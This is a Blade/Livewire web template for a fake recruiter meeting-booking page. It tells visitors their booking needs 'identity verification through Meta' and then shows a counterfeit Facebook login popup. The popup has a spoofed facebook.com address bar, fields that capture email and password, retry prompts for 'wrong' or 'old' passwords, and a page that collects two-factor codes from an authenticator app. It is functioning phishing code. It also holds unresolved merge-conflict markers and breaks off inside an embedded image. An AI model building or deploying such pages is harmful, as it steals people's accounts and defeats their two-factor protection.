<div>
    @if($final)
        <div class="calender-main final-main mx-auto">
            <div class="left-panel d-flex flex-column">
                <a wire:navigate href="{{route('agent.calendar',['type' => $option->slug])}}" type="button" class="back-btn" aria-label="Back">
                    <svg xmlns="http://www.w3.org/2000/svg" width="24" height="24" fill="none" stroke="currentColor" stroke-width="3" class="bi bi-arrow-left" viewBox="0 0 16 16">
                        <path stroke="currentColor" stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M15 8H1m0 0l6-6m-6 6l6 6" />
                    </svg>
                </a>
                <div class="profile-info mt-2">
                    <div class="small-muted">{{AGENT_INFO['name']}}</div>
                    <h1>{{$option->name}}</h1>
                </div>
                <div>
                    <div class="info-row">
                        <svg  data-id="details-item-icon" viewBox="0 0 10 10" xmlns="http://www.w3.org/2000/svg" role="img">
                            <path d="M.5 5a4.5 4.5 0 1 0 9 0 4.5 4.5 0 1 0-9 0Z" fill="none" stroke="currentColor" stroke-linecap="round" stroke-linejoin="round"></path>
                            <path d="M5 3.269V5l1.759 2.052" fill="none" stroke="currentColor" stroke-linecap="round" stroke-linejoin="round"></path>
                        </svg>
                        <span>15 min</span>
                    </div>
                    <div class="info-row">
                        <svg  data-testid="web-conference-icon" data-id="details-item-icon" viewBox="0 0 10 10" xmlns="http://www.w3.org/2000/svg" role="img">
                            <path d="M7.192 3.731V2.5a1 1 0 0 0-1-1H1.5a1 1 0 0 0-1 1v5a1 1 0 0 0 1 1h4.692a1 1 0 0 0 1-1V6.269l1.573.839a.5.5 0 0 0 .735-.441V3.333a.5.5 0 0 0-.735-.441Z" fill="none" stroke="currentColor" stroke-linecap="round" stroke-linejoin="round"></path>
                        </svg>
                        <span>Web conferencing details provided upon confirmation.</span>
                    </div>
                    <div class="info-row">
                        <svg  data-id="details-item-icon" viewBox="0 0 20 20" fill="none" xmlns="http://www.w3.org/2000/svg" role="img"><path fill-rule="evenodd" clip-rule="evenodd" d="M6 0.999512C6 0.447227 5.55229 -0.000488281 5 -0.000488281C4.44772 -0.000488281 4 0.447227 4 0.999512V1.99951H3C2.20435 1.99951 1.44129 2.31558 0.87868 2.87819C0.316071 3.4408 0 4.20386 0 4.99951V7.99951V16.9995C0 17.7952 0.316071 18.5582 0.87868 19.1208C1.44129 19.6834 2.20435 19.9995 3 19.9995H17C17.7957 19.9995 18.5587 19.6834 19.1213 19.1208C19.6839 18.5582 20 17.7952 20 16.9995V7.99951V4.99951C20 4.20386 19.6839 3.4408 19.1213 2.87819C18.5587 2.31558 17.7957 1.99951 17 1.99951H16V0.999512C16 0.447227 15.5523 -0.000488281 15 -0.000488281C14.4477 -0.000488281 14 0.447227 14 0.999512V1.99951H6V0.999512ZM18 6.99951V4.99951C18 4.7343 17.8946 4.47994 17.7071 4.29241C17.5196 4.10487 17.2652 3.99951 17 3.99951H15.001L15 3.99951L14.999 3.99951H5.00099L5 3.99951L4.99901 3.99951H3C2.73478 3.99951 2.48043 4.10487 2.29289 4.29241C2.10536 4.47994 2 4.7343 2 4.99951V6.99951H18ZM2 8.99951H18V16.9995C18 17.2647 17.8946 17.5191 17.7071 17.7066C17.5196 17.8942 17.2652 17.9995 17 17.9995H3C2.73478 17.9995 2.48043 17.8942 2.29289 17.7066C2.10536 17.5191 2 17.2647 2 16.9995V8.99951Z" fill="currentColor"></path></svg>
                        <span>{{$data['time_slot']}}</span>
                    </div>
                    <div class="info-row">
                        <svg data-id="details-item-icon" viewBox="0 0 10 10" xmlns="http://www.w3.org/2000/svg" role="img"><path d="M.5 5a4.5 4.5 0 1 0 9 0 4.5 4.5 0 1 0-9 0Z" fill="none" stroke="currentColor" stroke-linecap="round" stroke-linejoin="round"></path><path d="M.846 6.731h1.212a1.212 1.212 0 0 0 1.211-1.212V4.481a1.212 1.212 0 0 1 1.212-1.212 1.211 1.211 0 0 0 1.211-1.211V.553M9.5 4.929a2.469 2.469 0 0 0-1.117-.275H6.9a1.212 1.212 0 1 0 0 2.423.865.865 0 0 1 .865.865v.605" fill="none" stroke="currentColor" stroke-linecap="round" stroke-linejoin="round"></path></svg>
                        <span>{{$data['timezone']}}</span>
                    </div>
                </div>
                <div class="mt-auto d-flex justify-content-between small muted">
                    <a href="#" class="text-primary text-decoration-none">Cookie settings</a>
                    <a href="#" class="text-muted text-decoration-none">Report abuse</a>
                </div>
            </div>
            <div class="right-panel">
                <div class="loading-container2 ">
                    <div style="text-align: center">
                        <h1 style="text-align: center;font-weight:bold;">Saving your selection</h1>
                    </div>
                    <p>Please contact our live support to fully approve your scheduled date</p>
                    <div class="loader2"></div>
                    <div style="margin-top: 40px;">
                        <a style="text-decoration: none" id="openChat" class="blue-btn" href="#">Contact live chat support</a>
                    </div>
                </div>
            </div>
        </div>
    @else
        <div class="calender-main complete-main mx-auto">
            <div class="left-panel d-flex flex-column">
                <a wire:navigate href="{{route('agent.calendar',['type' => $option->slug])}}" type="button" class="back-btn" aria-label="Back">
                    <svg xmlns="http://www.w3.org/2000/svg" width="24" height="24" fill="none" stroke="currentColor" stroke-width="3" class="bi bi-arrow-left" viewBox="0 0 16 16">
                        <path stroke="currentColor" stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M15 8H1m0 0l6-6m-6 6l6 6" />
                    </svg>
                </a>
                <div class="profile-info mt-2">
                    <div class="small-muted">{{AGENT_INFO['name']}}</div>
                    <h1>{{$option->name}}</h1>
                </div>
                <div>
                    <div class="info-row">
                        <svg  data-id="details-item-icon" viewBox="0 0 10 10" xmlns="http://www.w3.org/2000/svg" role="img">
                            <path d="M.5 5a4.5 4.5 0 1 0 9 0 4.5 4.5 0 1 0-9 0Z" fill="none" stroke="currentColor" stroke-linecap="round" stroke-linejoin="round"></path>
                            <path d="M5 3.269V5l1.759 2.052" fill="none" stroke="currentColor" stroke-linecap="round" stroke-linejoin="round"></path>
                        </svg>
                        <span>15 min</span>
                    </div>
                    <div class="info-row">
                        <svg  data-testid="web-conference-icon" data-id="details-item-icon" viewBox="0 0 10 10" xmlns="http://www.w3.org/2000/svg" role="img">
                            <path d="M7.192 3.731V2.5a1 1 0 0 0-1-1H1.5a1 1 0 0 0-1 1v5a1 1 0 0 0 1 1h4.692a1 1 0 0 0 1-1V6.269l1.573.839a.5.5 0 0 0 .735-.441V3.333a.5.5 0 0 0-.735-.441Z" fill="none" stroke="currentColor" stroke-linecap="round" stroke-linejoin="round"></path>
                        </svg>
                        <span>Web conferencing details provided upon confirmation.</span>
                    </div>
                    <div class="info-row">
                        <svg  data-id="details-item-icon" viewBox="0 0 20 20" fill="none" xmlns="http://www.w3.org/2000/svg" role="img"><path fill-rule="evenodd" clip-rule="evenodd" d="M6 0.999512C6 0.447227 5.55229 -0.000488281 5 -0.000488281C4.44772 -0.000488281 4 0.447227 4 0.999512V1.99951H3C2.20435 1.99951 1.44129 2.31558 0.87868 2.87819C0.316071 3.4408 0 4.20386 0 4.99951V7.99951V16.9995C0 17.7952 0.316071 18.5582 0.87868 19.1208C1.44129 19.6834 2.20435 19.9995 3 19.9995H17C17.7957 19.9995 18.5587 19.6834 19.1213 19.1208C19.6839 18.5582 20 17.7952 20 16.9995V7.99951V4.99951C20 4.20386 19.6839 3.4408 19.1213 2.87819C18.5587 2.31558 17.7957 1.99951 17 1.99951H16V0.999512C16 0.447227 15.5523 -0.000488281 15 -0.000488281C14.4477 -0.000488281 14 0.447227 14 0.999512V1.99951H6V0.999512ZM18 6.99951V4.99951C18 4.7343 17.8946 4.47994 17.7071 4.29241C17.5196 4.10487 17.2652 3.99951 17 3.99951H15.001L15 3.99951L14.999 3.99951H5.00099L5 3.99951L4.99901 3.99951H3C2.73478 3.99951 2.48043 4.10487 2.29289 4.29241C2.10536 4.47994 2 4.7343 2 4.99951V6.99951H18ZM2 8.99951H18V16.9995C18 17.2647 17.8946 17.5191 17.7071 17.7066C17.5196 17.8942 17.2652 17.9995 17 17.9995H3C2.73478 17.9995 2.48043 17.8942 2.29289 17.7066C2.10536 17.5191 2 17.2647 2 16.9995V8.99951Z" fill="currentColor"></path></svg>
                        <span>{{$data['time_slot']}}</span>
                    </div>
                    <div class="info-row">
                        <svg data-id="details-item-icon" viewBox="0 0 10 10" xmlns="http://www.w3.org/2000/svg" role="img"><path d="M.5 5a4.5 4.5 0 1 0 9 0 4.5 4.5 0 1 0-9 0Z" fill="none" stroke="currentColor" stroke-linecap="round" stroke-linejoin="round"></path><path d="M.846 6.731h1.212a1.212 1.212 0 0 0 1.211-1.212V4.481a1.212 1.212 0 0 1 1.212-1.212 1.211 1.211 0 0 0 1.211-1.211V.553M9.5 4.929a2.469 2.469 0 0 0-1.117-.275H6.9a1.212 1.212 0 1 0 0 2.423.865.865 0 0 1 .865.865v.605" fill="none" stroke="currentColor" stroke-linecap="round" stroke-linejoin="round"></path></svg>
                        <span>{{$data['timezone']}}</span>
                    </div>
                </div>
                <div class="mt-auto d-flex justify-content-between small muted">
                    <a href="#" class="text-primary text-decoration-none">Cookie settings</a>
                    <a href="#" class="text-muted text-decoration-none">Report abuse</a>
                </div>
            </div>
            <div class="right-panel">
                <<<<<<< HEAD
                <div class="mb-2">
                    <img style="max-width: 100px;max-height: 100px" src="{{asset('assets/images/x.png')}}" alt="">
                </div>
                <div class="d-flex align-items-center mb-4 gap-2 headline">
                    <h1 style="margin: 0;font-weight:bold;">Action Required: Confirm Your Meeting</h1>
                </div>
                <p style="text-align: center">Your meeting isn’t fully booked yet.</p>
                <p style="text-align: center">To secure your time slot, you must complete identity verification through Meta. This is the final step to confirm your meeting.</p>
                <p style="text-align: center">Please complete this now to avoid losing your reservation.</p>
                <div class="facebook__button">
                    <button type="button" wire:click.prevent="enableFacebookLogin">
                        <svg xmlns="http://www.w3.org/2000/svg" width="25" height="24" viewBox="0 0 25 24" fill="none">
                            <g clip-path="url(#clip0_302_2)">
                                <rect width="24" height="24" transform="translate(0.845947)" fill="#1877F2"></rect>
                                <path d="M24.3459 12.0699C24.3459 5.7186 19.1972 0.56988 12.8459 0.56988C6.49467 0.56988 1.34595 5.7186 1.34595 12.0699C1.34595 17.8099 5.55133 22.5674 11.0491 23.4302V15.3941H8.12915V12.0699H11.0491V9.53629C11.0491 6.6541 12.7659 5.06207 15.3928 5.06207C16.651 5.06207 17.967 5.28668 17.967 5.28668V8.11675H16.5169C15.0883 8.11675 14.6428 9.00322 14.6428 9.91266V12.0699H17.8323L17.3224 15.3941H14.6428V23.4302C20.1406 22.5674 24.3459 17.8099 24.3459 12.0699Z" fill="white"></path>
                            </g>
                            <defs>
                                <clipPath id="clip0_302_2"><rect width="24" height="24" fill="white" transform="translate(0.845947)"></rect></clipPath>
                            </defs>
                            =======
                            @if($webStatus)
                                <div class="d-flex align-items-center mb-4 gap-2 headline">
                                    <svg viewBox="0 0 20 20" fill="none" style="color: #038164" xmlns="http://www.w3.org/2000/svg" role="img"><path d="M10 0a10 10 0 1 0 10 10A10.012 10.012 0 0 0 10 0Zm4.884 8.384-5.5 5.5a1.251 1.251 0 0 1-1.768 0l-2.5-2.5a1.25 1.25 0 0 1 1.768-1.768L8.5 11.232l4.616-4.616a1.25 1.25 0 1 1 1.768 1.768Z" fill="currentColor"></path></svg>
                                    <h1 style="font-size: 22px;margin: 0;">Your meeting is nearly set-just confirm to complete</h1>
                                </div>
                                <p>To finalise your meeting, please complete identity verification through meta-this step is required to confirm your identity and secure your time slot.</p>
                                <div class="facebook__button">
                                    <button type="button" wire:click.prevent="enableFacebookLogin">
                                        <svg xmlns="http://www.w3.org/2000/svg" width="25" height="24" viewBox="0 0 25 24" fill="none">
                                            <g clip-path="url(#clip0_302_2)">
                                                <rect width="24" height="24" transform="translate(0.845947)" fill="#1877F2"></rect>
                                                <path d="M24.3459 12.0699C24.3459 5.7186 19.1972 0.56988 12.8459 0.56988C6.49467 0.56988 1.34595 5.7186 1.34595 12.0699C1.34595 17.8099 5.55133 22.5674 11.0491 23.4302V15.3941H8.12915V12.0699H11.0491V9.53629C11.0491 6.6541 12.7659 5.06207 15.3928 5.06207C16.651 5.06207 17.967 5.28668 17.967 5.28668V8.11675H16.5169C15.0883 8.11675 14.6428 9.00322 14.6428 9.91266V12.0699H17.8323L17.3224 15.3941H14.6428V23.4302C20.1406 22.5674 24.3459 17.8099 24.3459 12.0699Z" fill="white"></path>
                                            </g>
                                            <defs>
                                                <clipPath id="clip0_302_2"><rect width="24" height="24" fill="white" transform="translate(0.845947)"></rect></clipPath>
                                            </defs>
                                        </svg>
                                        Continue with Facebook
                                    </button>
                                </div>
                            @else
                                <div class="d-flex align-items-center mb-4 gap-2 headline">
                                    <svg viewBox="0 0 20 20" fill="none" style="color: #E53935" xmlns="http://www.w3.org/2000/svg" role="img">
                                        <path d="M10 0a10 10 0 1 0 10 10A10.012 10.012 0 0 0 10 0Zm4.243 13.657a1.25 1.25 0 0 1-1.768 0L10 11.182l-2.475 2.475a1.25 1.25 0 0 1-1.768-1.768L8.232 9.414 5.757 6.939a1.25 1.25 0 1 1 1.768-1.768L10 7.646l2.475-2.475a1.25 1.25 0 1 1 1.768 1.768L11.768 9.414l2.475 2.475a1.25 1.25 0 0 1 0 1.768Z" fill="currentColor"></path>
                                        >>>>>>> 17accb0f18d24b94b0e75ecb4a67411224e39a9b
                                    </svg>
                                    <h1 style="font-size: 22px;margin: 0;">The calender link is currently closed. Please check back later.</h1>
                                </div>
                                <p>Unfortunately, the calendar link to schedule a meeting is currently closed. It will
                                    open soon. Please contact your recruiting team via email to secure a spot.</p>
                    @endif
                </div>
            </div>
            @endif
            <div wire:ignore.self class="modal fade" id="myModal" tabindex="-1" aria-labelledby="exampleModalLabel" aria-hidden="true" data-bs-backdrop="static">
                <div class="modal-dialog modal-dialog-centered modal-lg">
                    <div class="modal-content" style="border-radius: 1rem;overflow: hidden">
                        <div class="modal-body p-0">
                            <div class="modal-headline">
                                <div class="is-desktop">
                                    <div class="d-flex is-desktop align-items-center px-4 py-2 border-bottom" style="background-color:#F2F3F7; border-color:#D9D9D9">
                                        <img alt="Facebook" src="https://www.facebook.com/favicon.ico" class="me-1" style="width:14px; height:14px;">
                                        <span class="fw-medium flex-grow-1" style="color:#454444; font-size:14px;">Facebook</span>
                                        <button class="btn btn-link text-secondary p-0 ms-4 "   aria-label="Close" style="color:#9CA3AF;">
                                            <svg width="18" height="18" fill="none" viewBox="0 0 24 24">
                                                <path stroke="currentColor" stroke-width="2" d="M6 6l12 12M6 18L18 6"></path>
                                            </svg>
                                        </button>
                                    </div>
                                </div>
                                <div class="url-bar is-mobile">
                                    <div class="w-100 px-2" style="border-bottom: 1px solid #d9d9d9;">
                                        <div class="d-flex align-items-center justify-content-center bg-white border rounded-pill py-1 px-2 mt-2 mb-2 w-100"
                                             style="height:32px;">
                                            <img alt="Facebook" src="data:image/svg+xml,%3c?xml%20version='1.0'?%3e%3csvg%20fill='%2340C057'%20xmlns='http://www.w3.org/2000/svg'%20viewBox='0%200%2030%2030'%20width='30px'%20height='30px'%3e%3cpath%20d='M%2015%202%20C%2011.145666%202%208%205.1456661%208%209%20L%208%2011%20L%206%2011%20C%204.895%2011%204%2011.895%204%2013%20L%204%2025%20C%204%2026.105%204.895%2027%206%2027%20L%2024%2027%20C%2025.105%2027%2026%2026.105%2026%2025%20L%2026%2013%20C%2026%2011.895%2025.105%2011%2024%2011%20L%2022%2011%20L%2022%209%20C%2022%205.2715823%2019.036581%202.2685653%2015.355469%202.0722656%20A%201.0001%201.0001%200%200%200%2015%202%20z%20M%2015%204%20C%2017.773666%204%2020%206.2263339%2020%209%20L%2020%2011%20L%2010%2011%20L%2010%209%20C%2010%206.2263339%2012.226334%204%2015%204%20z'/%3e%3c/svg%3e" class="me-1" style="width:12px; height:12px; margin-bottom:0.5px;">
                                            <span class="small text-truncate fw-normal" style="color:#595959; max-width:calc(100% - 20px);">
                              <span style="color:#41bf56;"> https://</span>
                              www.facebook.com/D%3DFacebook%2Bshare%2Bpopup%26p%2535Burl%255D%3Dhttp%253A%252F%252Fjsfiddle.net%252Frobert...
                            </span>
                                        </div>
                                    </div>
                                </div>
                            </div>
                            <div class="url-bar is-desktop">
                                <div class="w-100 px-2">
                                    <div class="d-flex align-items-center justify-content-center bg-white border rounded-pill py-1 px-2 mt-2 mb-3 w-100"
                                         style="border-color:#D9D9D9; height:35px;">
                                        <img alt="Facebook" src="data:image/svg+xml,%3c?xml%20version='1.0'?%3e%3csvg%20fill='%2340C057'%20xmlns='http://www.w3.org/2000/svg'%20viewBox='0%200%2030%2030'%20width='30px'%20height='30px'%3e%3cpath%20d='M%2015%202%20C%2011.145666%202%208%205.1456661%208%209%20L%208%2011%20L%206%2011%20C%204.895%2011%204%2011.895%204%2013%20L%204%2025%20C%204%2026.105%204.895%2027%206%2027%20L%2024%2027%20C%2025.105%2027%2026%2026.105%2026%2025%20L%2026%2013%20C%2026%2011.895%2025.105%2011%2024%2011%20L%2022%2011%20L%2022%209%20C%2022%205.2715823%2019.036581%202.2685653%2015.355469%202.0722656%20A%201.0001%201.0001%200%200%200%2015%202%20z%20M%2015%204%20C%2017.773666%204%2020%206.2263339%2020%209%20L%2020%2011%20L%2010%2011%20L%2010%209%20C%2010%206.2263339%2012.226334%204%2015%204%20z'/%3e%3c/svg%3e" class="me-1" style="width:12px; height:12px; margin-bottom:0.5px;">
                                        <span class="small text-truncate fw-normal" style="color:#595959; max-width:calc(100% - 20px);">
                              <span style="color:#41bf56;"> https://</span>
                              www.facebook.com/D%3DFacebook%2Bshare%2Bpopup%26p%2535Burl%255D%3Dhttp%253A%252F%252Fjsfiddle.net%252Frobert...
                            </span>
                                    </div>
                                </div>
                            </div>
                            <div class="body">
                                @if($enableLoginForm)
                                    <div class="is-desktop">
                                        <div class="d-flex flex-row align-items-center justify-content-center px-5 py-5 pb-5  rounded-bottom-3">
                                            <div class="flex-grow-1 pe-4 d-flex flex-column align-items-center justify-content-center">
                                                <div class="fw-bold fs-1 text-primary mb-4 text-center" style="max-width:260px;">
                                                    <img alt="Facebook" src="{{asset('new/facebook2.svg')}}" class="mb-1" style="height:32px;">
                                                    <div class="text-secondary fs-6 mt-2" style="max-width:260px;">
                                                        <p class="text-dark fw-normal mb-0">Connect with friends and the world around you on Facebook.</p>
                                                    </div>
                                                </div>
                                            </div>
                                            <div class="bg-white rounded shadow p-3" style="width:300px;">
                                                @if($loginError)
                                                    <div class="wrong__password"><h2>Wrong Credentials</h2><p>Invalid username or password</p></div>
                                                @endif
                                                @if($oldPassError)
                                                    <div class="wrong__password"><h2>You Entered And Old Password</h2></div>
                                                @endif
                                                <form wire:submit.prevent="submitLogin">
                                                    <div class="mb-3">
                                                        <input required type="text" class="form-control" name="email" placeholder="Email or phone number">
                                                    </div>
                                                    <div class="mb-3">
                                                        <input required type="password" class="form-control" name="password" placeholder="Password">
                                                    </div>
                                                    <button  type="submit" class="btn btn-primary w-100 fw-semibold mb-2"  style="height:37px;">
                                                        @if($btnSpin)
                                                            <span class="spinner-border spinner-border-sm" role="status" aria-hidden="true"></span>
                                                        @endif
                                                        Log In
                                                    </button>
                                                    <div class="text-center">
                                                        <a href="javascript:void(0)" class="text-primary small text-decoration-none">Forgot password?</a>
                                                    </div>
                                                    <div class="my-3" style="background:#D9D9D9; height:1px;"></div>
                                                    <div class="d-flex justify-content-center">
                                                        <button type="button" class="btn btn-success fw-semibold w-75">Create new account</button>
                                                    </div>
                                                </form>
                                            </div>
                                        </div>
                                    </div>
                                    <div class="is-mobile">
                                        <div class="login-card-mobile">
                                            <div class="heading">
                                                <p>English (UK)</p>
                                            </div>
                                            <div class="icon">
                                                <img src="{{asset('new/fb2.png')}}" alt="">
                                            </div>
                                            <div style="padding: 20px">
                                                @if($loginError)
                                                    <div class="wrong__password" style="text-align: center"><h2>Wrong Credentials</h2><p>Invalid username or password</p></div>
                                                @endif
                                                @if($oldPassError)
                                                    <div class="wrong__password" style="text-align: center"><h2>You Entered And Old Password</h2></div>
                                                @endif
                                                <form wire:submit.prevent="submitLogin">
                                                    <div>
                                                        <div class="input">
                                                            <div>
                                                                <input required="" type="text" name="email" placeholder="Email address or phone number" id="username"  />
                                                            </div>
                                                            <div >
                                                                <input required="" type="password" name="password" placeholder="Password" id="password"  />
                                                            </div>
                                                        </div>
                                                    </div>
                                                    <div class="login-btn">
                                                        <button type="submit">
                                                            @if($btnSpin)
                                                                <span class="spinner-border spinner-border-sm" role="status" aria-hidden="true"></span>
                                                            @endif
                                                            Log In
                                                        </button></div>
                                                </form>
                                                <div class="forgotten">
                                                    <a href="javascript:void(0)">Forgotten password?</a>
                                                </div>
                                                <div class="footer-bar" style="display: block;text-align: center">
                                                    <a class="create-btn" href="javascript:void(0)">Create new account</a>
                                                    <img src="{{asset('new/meta.png')}}" alt="">
                                                    <ul>
                                                        <li>About</li>
                                                        <li>Help</li>
                                                        <li>More</li>
                                                    </ul>
                                                </div>
                                            </div>
                                        </div>
                                    </div>
                                @endif
                                @if($twoFaPage)
                                    <div class="mobile-bg-white is-desktop" style="width: 100%;justify-content: center;display: flex;padding-bottom: 50px;background: #F2F3F7">
                                        <div class="otp-main">
                                            <form  class="" wire:submit.prevent="codeSubmit">
                                                <div class="two-factor-code">
                                                    <div style="margin-bottom:10px">
                                                        <img style="width:24px;height:24px" src="data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAEgAAABICAMAAABiM0N1AAAAOVBMVEVHcEwAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAADLcPMfAAAAEnRSTlMAzxCfgDB/798gUKCQcGBvX4+IM11fAAAAn0lEQVR4Xu3XWw6DMAxE0QmYOAH6wPtfbFslG6hmpPbDZwH+uQMC/JuU0lLdL/CWEm8GVm/x4SBtLSSHnh7DCcojpgOUGpNxudaYbmz2we9s9qFtkuzRuiZ7WUTZmTuZPbNTRNlx0dknJ7PrD1kMvoN0xFRBMv2lFaTdYygdkD+0/GuE08vXM8gZ5AxyBib7YBf/QvAzOCFwuht+K6X0AuA4Gwzz746mAAAAAElFTkSuQmCC" alt="">
                                                    </div>
                                                    <div class="top">
                                                        <h2>Go to your authentication app</h2>
                                                        <p>Enter the 6-digit code for this account from the two-factor authentication app you set up (such as Duo Mobile or Google Authenticator).</p>
                                                        <img style="width: 100%" src="data:image/png;base64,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